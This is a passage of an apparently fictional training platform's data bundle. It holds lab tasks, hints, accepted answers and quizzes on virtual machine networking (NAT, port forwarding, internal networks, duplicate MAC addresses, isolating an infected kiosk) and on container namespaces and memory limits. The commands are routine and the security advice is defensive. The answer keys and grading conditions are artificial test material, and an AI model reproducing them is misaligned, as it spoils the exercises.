bottom.","Add port forwarding rule. Host Port 8080, Guest Port 80. The name is up to you.","Host Port <strong>8080</strong>, Guest Port <strong>80</strong>, OK. Or <code>slipway controlvm shop-web natpf1 &quot;web,tcp,,8080,,80&quot;</code>"],learnHtml:"The shop answers on port 80 of shop-web, but nobody can get there. With a rule, bench01 passes on everything that arrives at its port 8080.",answer:{cmds:['slipway controlvm shop-web natpf1 "web,tcp,,8080,,80"']},titleHtml:"bench01 cannot reach the shop. Forward port 8080 of bench01 to port 80 of <code>shop-web</code>"},{id:"word",title:"Now read the page of the shop from bench01. What is the code word?",type:"answer_submitted",prompt:"One word",accept:["lighthouse"],see:{t:"Port forwarding",id:"s-port-forwarding"},near:[{k:"ans",v:"ropes",html:"That is something they sell. The page names a code word for the test."}],hints:["Use the terminal of bench01, and the command that fetches a web page.","<code>curl http://localhost:8080</code>","The page says that the code word is <strong>lighthouse</strong>."],learnHtml:"Test it like a visitor. For your computer, the shop now seems to run on bench01 itself.",answer:{v:"lighthouse"},titleHtml:"Now read the page of the shop from bench01. What is the code word?"},{id:"kiosk",title:"`kiosk` uses a bridged adapter. Which address of the office network did it get?",type:"answer_submitted",prompt:"Address",accept:["10.20.4.151","10.20.4.151/24"],see:{t:"Five ways to plug in a cable",id:"s-five-ways-to-plug-in-a-cable"},near:[{k:"ans",v:"10.0.2.15",html:"That is the address of a NAT machine. kiosk is bridged."}],hints:["Look inside, or let the Guest Additions tell you.","In the window of kiosk: <code>ip -br a</code>. In the terminal: <code>slipway guestproperty get kiosk /Slipway/GuestInfo/Net/0/V4/IP</code>","It is <strong>10.20.4.151</strong>, an address between the servers of the office."],learnHtml:"A bridged machine asks the office network for an address, like any new computer. Everybody in the office can reach it, and it can reach everybody.",answer:{v:"10.20.4.151"},titleHtml:"<code>kiosk</code> uses a bridged adapter. Which address of the office network did it get?"},{id:"hostonly",title:"Only bench01 needs the kiosk. Attach it to the host-only adapter, and ping its new address from bench01",type:"simulated_state",condition:"vmis(kiosk, nics.0.mode, hostonly) && ping-ok ~ /^host (192\\.168\\.56\\.1\\d\\d)$/",see:{t:"Five ways to plug in a cable",id:"s-five-ways-to-plug-in-a-cable"},near:[{k:"if",cond:"vmis(kiosk, nics.0.mode, hostonly)",html:"The cable is in the right place. Now ping the new address from bench01. It begins with 192.168.56."}],hints:["Settings of kiosk, Network, Attached to. This works while it is running.","Choose Host-only Adapter. Then find the new address, and ping it from the terminal of bench01.","<code>slipway controlvm kiosk nic1 hostonly</code>, then <code>ping -c 1 192.168.56.101</code>"],learnHtml:"Nobody but bench01 needs to talk to the kiosk. So take it out of the office network. In a host-only network there are only the host, with the address 192.168.56.1, and its machines.",answer:{cmds:["slipway controlvm kiosk nic1 hostonly","ping -c 1 192.168.56.101"]},titleHtml:"Only bench01 needs the kiosk. Attach it to the host-only adapter, and ping its new address from bench01"},{id:"private",title:"Connect `shop-db` and the second card of `shop-web` with an internal network called `shop-net`",detail:"After that, only `shop-web` may reach `shop-db`. `shop-web` keeps its first card as it is.",type:"simulated_state",condition:"canreach(shop-web, shop-db) && cannotreach(shop-db, internet) && cannotreach(shop-db, office) && vmis(shop-db, nics.0.net, shop-net) && forwards(shop-web, 8080, 80)",see:{t:"A network with only the right members",id:"s-a-network-with-only-the-right-members"},near:[{k:"if",cond:"vmis(shop-web, nics.0.mode, intnet)",html:"You moved the first card of shop-web, and the visitors cannot reach it any more. Put it back to NAT with its port, and use Adapter 2."},{k:"if",cond:"vmis(shop-db, nics.0.net, shop-net) && !canreach(shop-web, shop-db)",html:"shop-db is in the new network. Now attach the second card of shop-web to it, with exactly the same name."},{k:"if",cond:"vmis(shop-web, nics.1.net, shop-net) && canreach(shop-db, office)",html:"The card of shop-web is right. shop-db still has its old connection."}],hints:["Two settings: Adapter 1 of shop-db, and Adapter 2 of shop-web. Both get the same mode and the same name.","Mode: Internal Network. Name: <code>shop-net</code>. Leave Adapter 1 of shop-web alone, or the port of the shop is gone.","<code>slipway controlvm shop-db nic1 intnet shop-net</code>, then <code>slipway controlvm shop-web nic2 intnet shop-net</code>"],learnHtml:"Now the shop. shop-db goes into an internal network, away from everything. shop-web gets the same network at its second card, and keeps the first one for the visitors. Only machines with the same network name see each other.",answer:{cmds:["slipway controlvm shop-db nic1 intnet shop-net","slipway controlvm shop-web nic2 intnet shop-net"]},titleHtml:"Connect <code>shop-db</code> and the second card of <code>shop-web</code> with an internal network called <code>shop-net</code>",detailHtml:"After that, only <code>shop-web</code> may reach <code>shop-db</code>. <code>shop-web</code> keeps its first card as it is."},{id:"talk",title:"From inside `shop-web`, ping the new address of `shop-db`",type:"simulated_state",condition:"ping-ok ~ /^shop-web 192\\.168\\.77\\./ && canreach(shop-web, shop-db)",see:{t:"A network with only the right members",id:"s-a-network-with-only-the-right-members"},near:[{k:"if",cond:"ping-fail ~ /^host 192\\.168\\.77/",html:"bench01 is not in this network, and that is the idea. Ping from inside shop-web."}],hints:["In the window of shop-db: <code>ip -br a</code>. There are tabs in the window for all running machines.","The address begins with 192.168.77. Go back to shop-web, and ping it.","In shop-web: <code>ping -c 1 192.168.77.101</code>. If that is shop-web itself, take .102."],learnHtml:"Trust the picture, but test the line. First you need the address that shop-db has now.",answer:{cmds:["slipway startvm shop-web --type separate","[vmwin] ping -c 1 192.168.77.101"]},titleHtml:"From inside <code>shop-web</code>, ping the new address of <code>shop-db</code>"},{id:"silent",title:"Inside `shop-db`, try `ping -c 1 10.20.4.20`. What does it answer?",type:"answer_submitted",prompt:"The message",accept:["network is unreachable","connect: network is unreachable","ping: connect: network is unreachable","/network is unreachable/"],see:{t:"A network with only the right members",id:"s-a-network-with-only-the-right-members"},near:[{k:"ans",v:"100% packet loss",html:"That would mean that packets are sent and lost. Here not even that. Read the message in shop-db."}],hints:["Type the command in the window of shop-db.","<code>ip r</code> shows why: there is no line that begins with default.","It says <strong>Network is unreachable</strong>. There is no way out at all."],learnHtml:"Now the other side. If somebody breaks into the database, how far can they get? Address 10.20.4.20 is web01 in the office.",answer:{v:"network is unreachable"},titleHtml:"Inside <code>shop-db</code>, try <code>ping -c 1 10.20.4.20</code>. What does it answer?"},{id:"loss",title:"`tug-1` and `tug-2` have trouble. Run `ping -c 4 10.20.4.152` on bench01. How many percent of the packets are lost?",type:"answer_submitted",prompt:"Percent",accept:["50","50%","50 percent"],see:{t:"Twins in the network",id:"s-twins-in-the-network"},near:[{k:"ans",v:"0",html:"Look at the summary at the end, and use -c 4."},{k:"ans",v:"100",html:"Then none would come back. Count again."}],hints:["Run the command from the task in the terminal of bench01.","The answer is in the line that says how many packets were received.","4 packets transmitted, 2 received: <strong>50</strong>% packet loss."],learnHtml:"Somebody copied tug-1 and kept its MAC address. Now two machines claim to be the same one. The network gives both of them the same IP address, and the packets go to one or the other.",answer:{v:"50"},titleHtml:"<code>tug-1</code> and <code>tug-2</code> have trouble. Run <code>ping -c 4 10.20.4.152</code> on bench01. How many percent of the packets are lost?"},{id:"mac",title:"Both have the same MAC address. Give `tug-2` a new one",detail:"The machine has to be off for that.",type:"simulated_state",condition:"vm(tug-2) && !vmis(tug-2, nics.0.mac, 52:54:00:7a:11:0c) && vmis(tug-1, nics.0.mac, 52:54:00:7a:11:0c)",see:{t:"Twins in the network",id:"s-twins-in-the-network"},near:[{k:"if",cond:"vmup(tug-2)",html:"tug-2 is running. Shut it down, then change the address."},{k:"if",cond:"!vmis(tug-1, nics.0.mac, 52:54:00:7a:11:0c)",html:"You changed tug-1, the original. That repairs it as well, but others may know its address. Give it back 5254007A110C, and change tug-2."}],hints:["Shut down tug-2 first. The address is part of the hardware.","Settings, Network. The small button next to the MAC address makes a new one. OK.","<code>slipway controlvm tug-2 acpipowerbutton</code>, then <code>slipway modifyvm tug-2 --macaddress1 auto</code>"],learnHtml:"Compare the two under Settings, Network: 5254007A110C appears twice. In a real network this fault can hide for weeks. A new address for one of them is enough.",answer:{cmds:["slipway controlvm tug-2 acpipowerbutton","slipway modifyvm tug-2 --macaddress1 auto"]},titleHtml:"Both have the same MAC address. Give <code>tug-2</code> a new one",detailHtml:"The machine has to be off for that."},{id:"cable",title:"The kiosk shows strange advertisements. Cut it off at once, but leave it running",type:"simulated_state",condition:"vmup(kiosk) && (vmis(kiosk, nics.0.cable, false) || vmis(kiosk, nics.0.mode, none))",see:{t:"Pull the plug",id:"s-pull-the-plug"},near:[{k:"if",cond:"vmstate(kiosk, off)",html:"Now its memory is lost, and the traces with it. Start it again. This time, pull only the cable."}],hints:["The window of the kiosk has a menu for its devices.","Devices, Network: disconnect adapter 1. Or take the tick away from Cable Connected in the settings.","<code>slipway controlvm kiosk setlinkstate1 off</code>"],learnHtml:"If something looks infected, you want two things: nobody gets in or out any more, and nothing is lost. Powering off destroys the memory. So pull the virtual cable.",answer:{cmds:["slipway controlvm kiosk setlinkstate1 off"]},titleHtml:"The kiosk shows strange advertisements. Cut it off at once, but leave it running"}],flags:[],quiz:[{id:"q1",prompt:"A machine is behind NAT. Which connection works without further settings?",options:["None, NAT blocks everything in both directions","From the machine to the internet","From another NAT machine to this one","From the office to the machine"],correct:1,explanation:"NAT lets the guest call out. To let somebody in, you forward a port.",promptHtml:"A machine is behind NAT. Which connection works without further settings?",optionsHtml:["None, NAT blocks everything in both directions","From the machine to the internet","From another NAT machine to this one","From the office to the machine"],explHtml:"NAT lets the guest call out. To let somebody in, you forward a port."},{id:"q2",prompt:"Which mode puts a machine into the office network like a real computer?",options:["Bridged","Host-only","NAT","Internal"],correct:0,explanation:"It gets an own address there. So it also needs the same care as a real computer: updates, a firewall, a name in the inventory.",promptHtml:"Which mode puts a machine into the office network like a real computer?",optionsHtml:["Bridged","Host-only","NAT","Internal"],explHtml:"It gets an own address there. So it also needs the same care as a real computer: updates, a firewall, a name in the inventory."},{id:"q3",prompt:"You want to analyse malware. Why is NAT a bad choice?",options:["NAT changes the files of the sample","It is too slow for the analysis","The host loses its own connection","The machine can still reach the office"],correct:3,explanation:"NAT hides the machine from the outside. It does not stop the machine from calling out.",promptHtml:"You want to analyse malware. Why is NAT a bad choice?",optionsHtml:["NAT changes the files of the sample","It is too slow for the analysis","The host loses its own connection","The machine can still reach the office"],explHtml:"NAT hides the machine from the outside. It does not stop the machine from calling out."},{id:"q4",prompt:"Two machines have the same MAC address in one network. What do you see?",options:["A clear error message on both machines","Nothing, the switch gives one of them a new address","Both work, and the network gets faster","Connections that break again and again"],correct:3,explanation:"The switch sends the packets now to one, now to the other. It is one of the hardest faults to find, and it often begins with a clone.",promptHtml:"Two machines have the same MAC address in one network. What do you see?",optionsHtml:["A clear error message on both machines","Nothing, the switch gives one of them a new address","Both work, and the network gets faster","Connections that break again and again"],explHtml:"The switch sends the packets now to one, now to the other. It is one of the hardest faults to find, and it often begins with a clone."},{id:"q5",prompt:"A machine behaves strangely. Why is pulling its virtual cable better than powering it off?",options:["It is faster than waiting for the shutdown","It repairs the network card of the machine","The attacker does not notice that anything happened","The traces in its memory are not lost"],correct:3,explanation:"Running programs and connections live in memory. Cut the network first, then take a snapshot with memory, and then investigate.",promptHtml:"A machine behaves strangely. Why is pulling its virtual cable better than powering it off?",optionsHtml:["It is faster than waiting for the shutdown","It repairs the network card of the machine","The attacker does not notice that anything happened","The traces in its memory are not lost"],explHtml:"Running programs and connections live in memory. Cut the network first, then take a snapshot with memory, and then investigate."}],groups:[{title:"Behind the host",checks:["addr","map","office"]},{title:"Let one thing in",checks:["forward","word","kiosk","hostonly"]},{title:"A private line",checks:["private","talk","silent"]},{title:"Twins, and a guest who misbehaves",checks:["loss","mac","cable"]}],walk:`<ol>
<li>shop-web, Show: <code>ip -br a</code>: 10.0.2.15</li>
<li>Tools, Reachable from: shop-web. The internet and the office yes, shop-db no</li>
<li>In shop-web: <code>ping -c 1 web01</code></li>
<li>Settings of shop-web, Network, Add port forwarding rule: 8080 to 80</li>
<li><code>curl http://localhost:8080</code>: lighthouse</li>
<li><code>slipway guestproperty get kiosk /Slipway/GuestInfo/Net/0/V4/IP</code>, or <code>ip -br a</code> in its window</li>
<li>Settings of kiosk, Network: Host-only Adapter. Then <code>ping -c 1 192.168.56.101</code></li>
<li>shop-db, Adapter 1: Internal Network, shop-net. shop-web, Adapter 2: Internal Network, shop-net</li>
<li><code>ip -br a</code> in shop-db shows 192.168.77.101 or .102. In shop-web: <code>ping -c 1</code> with that address</li>
<li>In shop-db: Network is unreachable</li>
<li>50 percent</li>
<li>Shut tug-2 down, Settings, Network, the button next to the MAC address</li>
<li>Window of kiosk, Devices, disconnect adapter 1</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What the five network modes do</li>
<li>How to open one port of a machine behind NAT</li>
<li>How to build a network that only some machines share</li>
<li>How to find two cards with the same address, and how to isolate a machine</li>
</ul>
<h2 id="s-five-ways-to-plug-in-a-cable">Five ways to plug in a cable</h2>
<p>A virtual machine has a virtual network card. The setting <strong>Attached to</strong> decides where its cable goes.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Mode</th>
<th>The machine is...</th>
<th>Example address</th>
</tr>
</thead>
<tbody><tr>
<td><strong>NAT</strong></td>
<td>behind the host, like your laptop behind the router at home</td>
<td>10.0.2.15</td>
</tr>
<tr>
<td><strong>Bridged Adapter</strong></td>
<td>a computer of its own in the same network as the host</td>
<td>10.20.4.151</td>
</tr>
<tr>
<td><strong>Host-only Adapter</strong></td>
<td>in a small network with the host and other machines</td>
<td>192.168.56.101</td>
</tr>
<tr>
<td><strong>Internal Network</strong></td>
<td>in a network of machines, without the host</td>
<td>192.168.77.101</td>
</tr>
<tr>
<td><strong>Not attached</strong></td>
<td>without a cable</td>
<td>none</td>
</tr>
</tbody></table></div>
<p>Who can reach whom?</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>NAT</th>
<th>Bridged</th>
<th>Host-only</th>
<th>Internal</th>
</tr>
</thead>
<tbody><tr>
<td>Machine to the internet and the office</td>
<td>yes</td>
<td>yes</td>
<td>no</td>
<td>no</td>
</tr>
<tr>
<td>Office to the machine</td>
<td>no</td>
<td>yes</td>
<td>no</td>
<td>no</td>
</tr>
<tr>
<td>Host to the machine</td>
<td>only forwarded ports</td>
<td>yes</td>
<td>yes</td>
<td>no</td>
</tr>
<tr>
<td>Machine to machine</td>
<td>no</td>
<td>yes</td>
<td>yes</td>
<td>yes, with the same network name</td>
</tr>
</tbody></table></div>
<p><code>ip -br a</code> shows the addresses in the guest, <code>ip r</code> shows the way out. If there is no line <code>default</code>, there is no way out. Slipway draws all of this under <strong>Tools</strong>.</p>
<p>Every NAT machine has its own little network, so every one of them can have the address 10.0.2.15. That is not a fault. They never meet.</p>
<blockquote>
<p>VirtualBox works in the same way, with the same default addresses. One difference: Slipway gives addresses to machines in an internal network. In VirtualBox you have to set them by hand there, or start a DHCP server for it.</p>
</blockquote>
<h2 id="s-nat-is-not-a-wall">NAT is not a wall</h2>
<p><strong>NAT</strong> means Network Address Translation. The host sends the packets of the guest out under its own address. Answers come back, but nobody outside can begin a conversation.</p>
<p>That protects the guest a little. It does <strong>not</strong> protect others from the guest. A machine behind NAT reaches the internet, and also every server that the host can reach. For an unknown program, choose Internal Network or Not attached.</p>
<h2 id="s-port-forwarding">Port forwarding</h2>
<p>To let one service in, you forward a port: what arrives at port 8080 of the host goes to port 80 of the guest.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Where</th>
<th>How</th>
</tr>
</thead>
<tbody><tr>
<td>Window</td>
<td>Settings, Network, Port Forwarding Rules: Name <code>web</code>, Host Port <code>8080</code>, Guest Port <code>80</code></td>
</tr>
<tr>
<td>Machine is off</td>
<td><code>slipway modifyvm shop-web --natpf1 &quot;web,tcp,,8080,,80&quot;</code></td>
</tr>
<tr>
<td>Machine is running</td>
<td><code>slipway controlvm shop-web natpf1 &quot;web,tcp,,8080,,80&quot;</code></td>
</tr>
</tbody></table></div>
<p>The six fields are: name, protocol, host address, host port, guest address, guest port. The 1 in <code>natpf1</code> is the number of the network card. If the host address is empty, the port is open for the whole network of the host. With <code>127.0.0.1</code> there, only the host itself can use it.</p>
<p>Then <code>curl http://localhost:8080</code> on the host shows the page of the guest. Ports below 1024 are reserved for the system, so people take 8080 for a web server.</p>
<h2 id="s-a-network-with-only-the-right-members">A network with only the right members</h2>
<p>A database should not be reachable for everybody. The common design:</p>
<pre><code>          internet, office
                 |
          NAT, port 8080
                 |
   card 1  [ shop-web ]  card 2
                            |
              internal network shop-net
                            |
                       [ shop-db ]
</code></pre>
<p>shop-web has two cards, one in each network. shop-db has only one, in the internal network. Whoever wants the database has to get through shop-web first. Splitting a network like this is called <strong>segmentation</strong>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Task</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>Attach card 1 of a running machine</td>
<td><code>slipway controlvm shop-db nic1 intnet shop-net</code></td>
</tr>
<tr>
<td>Attach card 2</td>
<td><code>slipway controlvm shop-web nic2 intnet shop-net</code></td>
</tr>
</tbody></table></div>
<h2 id="s-twins-in-the-network">Twins in the network</h2>
<p>Each network card has a <strong>MAC address</strong>, the hardware address, for example <code>52:54:00:7a:11:0c</code>. Switches use it to deliver packets, and DHCP uses it to hand out IP addresses. In one network, every MAC address must exist only once.</p>
<p>A clone can keep the address of the original. Then two machines get the same IP address, and the packets go now to one, now to the other. You see <code>ping</code> with 50% loss, and connections that break without a reason.</p>
<pre><code>slipway showvminfo tug-1 | grep MAC
slipway modifyvm tug-2 --macaddress1 auto     while it is off
</code></pre>
<h2 id="s-pull-the-plug">Pull the plug</h2>
<p>When a machine looks infected, first cut the connection, and leave it running. The programs and connections in its memory are evidence.</p>
<ul>
<li>In the window of the machine: Devices, Network, disconnect adapter</li>
<li><code>slipway controlvm kiosk setlinkstate1 off</code></li>
</ul>
<p>Then take a snapshot with memory, and look at it in peace.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/125/b/final" target="_blank" rel="noopener noreferrer">NIST SP 800-125B, Secure Virtual Network Configuration for VM Protection</a></li>
<li><a href="https://www.virtualbox.org/manual/ch06.html" target="_blank" rel="noopener noreferrer">Virtual networking in the manual of VirtualBox</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"macvendor",title:"Every card has a maker",story:"The first half of a MAC address names the maker, from a public list of the IEEE. Virtual machines give themselves away: VirtualBox uses 08:00:27, and VMware 00:0C:29. The 52:54:00 of QEMU is not in the list at all. It has the mark for addresses that somebody made up.",clue:"Ask for the maker of a network card: search the output of `slipway` for `5254`.",when:"tried(/grep.*52:?54/i)",link:["Search the list of makers","https://standards-oui.ieee.org/"],clueHtml:"Ask for the maker of a network card: search the output of <code>slipway</code> for <code>5254</code>."},{id:"doomrouter",title:"Forward me to the past",story:"Port 8080 is only a habit. Port 80 needs root on Unix, so people who tested web servers took a number that is easy to remember: 80, twice. In the 1990s it became the usual port for web proxies, and it stuck.",clue:"Try to use the port of kings for your rule: forward port 80 of bench01.",when:"sw.error ~ /belongs to the system/ || slipway-error ~ /belongs to the system/",clueHtml:"Try to use the port of kings for your rule: forward port 80 of bench01."},{id:"honeypot",title:"The village that did not exist",story:"Some people build machines to be attacked. They are called honeypots: they look weak, have no real purpose, and so every visitor is suspicious. The Honeynet Project has done it since 1999, and shares what it learns.",clue:"Build a trap. Rename any machine that is off, or make a new one, and call it `honeypot`.",when:"vm(honeypot)",link:["The Honeynet Project","https://www.honeynet.org/"],clueHtml:"Build a trap. Rename any machine that is off, or make a new one, and call it <code>honeypot</code>."}]},{schema_version:1,id:"04-inside-a-container",title:"What a container really is",summary:"Start your first containers, then take the magic apart. Namespaces, control groups and layers are normal parts of Linux, and you can use them with your own hands.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["containers","docker","namespaces","cgroups","layers"],objectives:["Say how a container differs from a virtual machine","See the processes of a container from both sides","Build a namespace by hand","Limit memory and recognise what happens","Explain where the changes of a container go"],standards:{nist:["SP 800-190"],mitre_attack:["T1610"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["containers"],world:{admin:!0},apps:["terminal","boxview","guide"],open:["terminal"],banner:!1,notify:{title:"Everybody says containers",body:"From Mary: ops wants to move the berth board into containers. I nodded in the meeting. Can you find out what a container is, and tell me in plain words?",icon:"report"},docker:{images:["alpine:3.20"],run:["docker run -d --name web nginx:1.27-alpine"],ago:2}},checks:[{id:"hello",title:"Start your first container: `docker run hello-world`",type:"simulated_state",condition:"typed(/^(sudo )?docker (container )?run( .*)? hello-world/) && image(hello-world)",see:{t:"First commands",id:"s-first-commands"},near:[{k:"prog",name:"docker"}],hints:["Type the command from the task, and read what it prints.","The first lines say that the image is not here, and is pulled.","<code>docker run hello-world</code>"],learnHtml:"<code>docker run</code> does three things: it fetches the image if it is not here yet, makes a container from it, and starts the program inside. The small program of this image only prints a text about these steps.",answer:{cmds:["docker run hello-world"]},titleHtml:"Start your first container: <code>docker run hello-world</code>"},{id:"over",title:"`docker ps` does not show it any more. Show the stopped ones, too. With which code did `hello-world` exit?",type:"answer_submitted",prompt:"Exit code",accept:["0","exited (0)","(0)"],see:{t:"First commands",id:"s-first-commands"},near:[{k:"ans",v:"1",html:"1 would mean that something went wrong. Look at the line of hello-world."}],hints:["<code>docker ps</code> shows only what is running. There is an option for all.","<code>docker ps -a</code>, and then the column STATUS.","It says Exited (<strong>0</strong>)."],learnHtml:"A container lives as long as its program. This program wrote its text and ended, so the container has ended, too. It is not gone. Every program leaves a number behind when it ends, and 0 means success.",answer:{v:"0"},titleHtml:"<code>docker ps</code> does not show it any more. Show the stopped ones, too. With which code did <code>hello-world</code> exit?"},{id:"system",title:"Run `cat /etc/os-release` in a new `alpine:3.20` container. Which VERSION_ID does it show?",detail:"Add `--rm`, so that the container is removed afterwards.",type:"answer_submitted",prompt:"Version",accept:["3.20.3"],see:{t:"The idea",id:"s-the-idea"},near:[{k:"ans",v:"24.04",html:"That is files01 itself. Run the command in the container."},{k:"ans",v:"3.20",html:"Nearly. Copy the whole number from the line VERSION_ID."}],hints:["A command at the end of <code>docker run</code> runs inside the container.","<code>docker run --rm alpine:3.20 cat /etc/os-release</code>","The line VERSION_ID says <strong>3.20.3</strong>. It is Alpine Linux."],learnHtml:"An image brings its own files. So a container can look like another Linux system than the host. files01 runs Ubuntu. What does this one say?",answer:{v:"3.20.3"},titleHtml:"Run <code>cat /etc/os-release</code> in a new <code>alpine:3.20</code> container. Which VERSION_ID does it show?",detailHtml:"Add <code>--rm</code>, so that the container is removed afterwards."},{id:"kernel",title:"Now ask the same container system for its kernel: `uname -r`. Which one is it?",detail:"Compare with `uname -r` on files01 itself.",type:"answer_submitted",prompt:"Kernel version",accept:["6.8.0-49-generic"],see:{t:"The idea",id:"s-the-idea"},near:[],hints:["<code>uname -r</code> prints the version of the kernel. Run it twice, once in the container and once on files01.","<code>docker run --rm alpine:3.20 uname -r</code>","Both print <strong>6.8.0-49-generic</strong>. There is only one kernel, the one of the host."],learnHtml:"Now the most important difference to a virtual machine. The files are from Alpine, but which kernel is running? Compare inside and outside.",answer:{v:"6.8.0-49-generic"},titleHtml:"Now ask the same container system for its kernel: <code>uname -r</code>. Which one is it?",detailHtml:"Compare with <code>uname -r</code> on files01 itself."},{id:"enter",title:"Go into a container. Start a shell in `alpine:3.20`, call the container `box`, and look at its processes with `ps`",detail:"`exit` brings you back.",type:"simulated_state",condition:"in-box == box && ps-in-box == box",see:{t:"Blinkers: namespaces",id:"s-blinkers-namespaces"},near:[{k:"if",cond:"in-box == box && !ps-in-box",html:"You are inside. Now type <code>ps</code>."},{k:"cmd",re:"docker run (?!.*-it).*alpine",fl:"",html:"Without <code>-it</code>, the shell has no keyboard and ends at once."},{k:"cmd",re:"docker run -it alpine",fl:"",html:"Good, but give the container the name <code>box</code>: <code>--name box</code> before the image."},{k:"if",cond:"box(box) && !ps-in-box",html:"The container <code>box</code> is there, but you have not looked at its processes. Start it again with <code>docker start -ai box</code>, and type <code>ps</code>."}],hints:["You need <code>-it</code>, <code>--name</code>, the image, and the program <code>sh</code>.","<code>docker run -it --name box alpine:3.20 sh</code>. Then type <code>ps</code>.","<code>docker run -it --name box alpine:3.20 sh</code>, then <code>ps</code>. Your shell has the number 1. <code>exit</code> ends it, and the container with it."],learnHtml:"Now go inside. With <code>-it</code> you get a shell in the container. Look at the prompt: you are root in another world. <code>ps</code> shows only what this world contains.",answer:{cmds:["docker run -it --name box alpine:3.20 sh","ps","exit"]},titleHtml:"Go into a container. Start a shell in <code>alpine:3.20</code>, call the container <code>box</code>, and look at its processes with <code>ps</code>",detailHtml:"<code>exit</code> brings you back."},{id:"outside",title:"The container `web` has been running for two days. Show its processes from the outside, with their numbers on files01",type:"simulated_state",condition:"top-box == web || typed(/^(sudo )?ps .*(aux|-ef|-e)\\b.*nginx/)",see:{t:"Blinkers: namespaces",id:"s-blinkers-namespaces"},near:[],hints:["docker has a command that sounds like the task manager of Linux.","<code>docker top</code> and the name of the container. Or search in the list of all processes.","<code>docker top web</code>. Compare it with <code>docker exec web ps</code>, where nginx has the number 1."],learnHtml:"From the outside, there is no mystery. The processes of <code>web</code> are normal processes of files01, with normal numbers. Whoever is root on the host sees them all.",answer:{cmds:["docker top web"]},titleHtml:"The container <code>web</code> has been running for two days. Show its processes from the outside, with their numbers on files01"},{id:"count",title:"Each container has its own list of processes. How many PID namespaces are there on files01 now?",detail:"`sudo lsns -t pid`",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Blinkers: namespaces",id:"s-blinkers-namespaces"},near:[{k:"ans",v:"1",html:"Did you use <code>sudo</code>? Without it you see only your own."},{k:"ans",v:"3",html:"Is one more container still running? <code>docker ps</code> shows it. Stop it, and count again."}],hints:["<code>sudo lsns -t pid</code>. Your password is shellschool.","Count the lines below the heading.","There are <strong>2</strong>: one for files01, and one for web."],learnHtml:"<code>lsns</code> lists the namespaces of the system. The host has one of each kind, and every running container gets new ones. A stopped container has none, because it is not running.",answer:{v:"2"},titleHtml:"Each container has its own list of processes. How many PID namespaces are there on files01 now?",detailHtml:"<code>sudo lsns -t pid</code>"},{id:"uts",title:"Make a namespace yourself: start `sudo unshare --uts bash`, change the host name to `box7` in it, and leave",type:"simulated_state",condition:"hostname-ns == box7 && host(files01)",see:{t:"Blinkers: namespaces",id:"s-blinkers-namespaces"},near:[{k:"if",cond:"hostname-host",html:"You changed the name of files01 itself, outside of a namespace. Put it back with <code>sudo hostname files01</code>, and begin with <code>sudo unshare --uts bash</code>."},{k:"if",cond:"hostname-ns == box7",html:"The name is changed inside. Now leave the shell with <code>exit</code>."},{k:"cmd",re:"^unshare",fl:"",html:"Making this namespace needs root rights: <code>sudo unshare --uts bash</code>."}],hints:["Three steps: start the shell, change the name, leave.","In the new shell: <code>hostname box7</code>, then <code>hostname</code> to check, then <code>exit</code>.","<code>sudo unshare --uts bash</code>, <code>hostname box7</code>, <code>exit</code>. After that, <code>hostname</code> says files01 again."],learnHtml:"You do not need docker for this. <code>unshare</code> starts a program in a new namespace. The one for the host name is called uts. In the new shell you may call the computer what you like, and nobody outside notices.",answer:{cmds:["sudo unshare --uts bash","hostname box7","exit"]},titleHtml:"Make a namespace yourself: start <code>sudo unshare --uts bash</code>, change the host name to <code>box7</code> in it, and leave"},{id:"pid",title:"Do the same with processes: `sudo unshare --pid --fork --mount-proc bash`, then `ps aux`. Leave again",type:"simulated_state",condition:"ps-ns && host(files01)",see:{t:"Blinkers: namespaces",id:"s-blinkers-namespaces"},near:[{k:"if",cond:"ps-ns",html:"You have seen it. Now leave the shell with <code>exit</code>."}],hints:["Copy the command from the task, then look at the processes.","In the new shell: <code>ps aux</code>. How many are left?","<code>sudo unshare --pid --fork --mount-proc bash</code>, <code>ps aux</code>, <code>exit</code>"],learnHtml:"This is what <code>docker run</code> did with your shell: a new list of processes, where the first one has the number 1. <code>--fork</code> starts the shell as a new process, and <code>--mount-proc</code> lets <code>ps</code> read the new list.",answer:{cmds:["sudo unshare --pid --fork --mount-proc bash","ps aux","exit"]},titleHtml:"Do the same with processes: <code>sudo unshare --pid --fork --mount-proc bash</code>, then <code>ps aux</code>. Leave again"},{id:"ip",title:"`web` also has its own network. Which IP address does it have?",type:"answer_submitted",prompt:"Address",accept:["172.17.0.2","172.17.0.2/16"],see:{t:"Blinkers: namespaces",id:"s-blinkers-namespaces"},near:[{k:"ans",v:"172.17.0.1",html:"That is files01 itself in this network, the gateway."},{k:"ans",v:"10.20.4.17",html:"That is files01 in the office. What does the container have?"}],hints:["<code>docker inspect web</code> prints everything about the container. It is long, so search in it.","<code>docker inspect web | grep IPAddress</code>, or <code>docker exec web ip a</code>","The address is <strong>172.17.0.2</strong>."],learnHtml:"The network is separate, too. <code>web</code> has its own card with its own address in a small network that docker has made on files01. Lab 9 is about these networks.",answer:{v:"172.17.0.2"},titleHtml:"<code>web</code> also has its own network. Which IP address does it have?"},{id:"limit",title:"Run `registry.harbourline.lab/tide-model:3` with at most 256 MB of memory, and call the container `tide`",type:"simulated_state",condition:"oomed(tide) && boxis(tide, HostConfig.Memory, 268435456)",see:{t:"Limits: control groups",id:"s-limits-control-groups"},near:[{k:"if",cond:"box(tide) && !boxis(tide, HostConfig.Memory, 268435456)",html:"There is a container called tide, but without the limit of 256 MB. Remove it with <code>docker rm -f tide</code>, and use <code>-m 256m</code>."}],hints:["The option for memory is <code>-m</code>, and stands before the image.","<code>docker run --name tide -m 256m</code> and then the image.","<code>docker run --name tide -m 256m registry.harbourline.lab/tide-model:3</code>"],learnHtml:"Without limits, a container may use all the memory of the host. The tide model is hungry: it needs 900 MB. Give it a limit of 256 MB, and watch.",answer:{cmds:["docker run --name tide -m 256m 